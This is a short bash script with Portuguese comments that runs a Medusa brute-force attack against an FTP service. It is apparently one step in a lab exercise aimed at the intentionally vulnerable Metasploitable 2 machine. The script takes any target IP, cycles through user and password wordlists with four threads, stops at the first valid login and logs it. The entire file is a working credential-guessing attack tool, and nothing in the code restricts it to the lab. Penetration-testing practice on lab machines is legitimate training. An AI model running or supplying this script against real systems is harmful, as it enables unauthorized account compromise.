#!/bin/bash
# ==============================================================================
# 02_ftp_bruteforce.sh
# Ataque de força bruta ao serviço FTP do Metasploitable 2 usando Medusa.
#
# Uso:
#   chmod +x 02_ftp_bruteforce.sh
#   ./02_ftp_bruteforce.sh <IP_DO_ALVO>
# ==============================================================================

set -euo pipefail

ALVO="${1:-}"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

if [ -z "$ALVO" ]; then
  echo "Uso: $0 <IP_DO_ALVO>"
  exit 1
fi

echo "[+] Iniciando ataque de força bruta FTP contra $ALVO"
medusa -h "$ALVO" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M ftp \
       -t 4 \
       -f \
       -O "ftp_resultado_${ALVO}.log"

echo "[+] Ataque finalizado. Resultado salvo em ftp_resultado_${ALVO}.log"
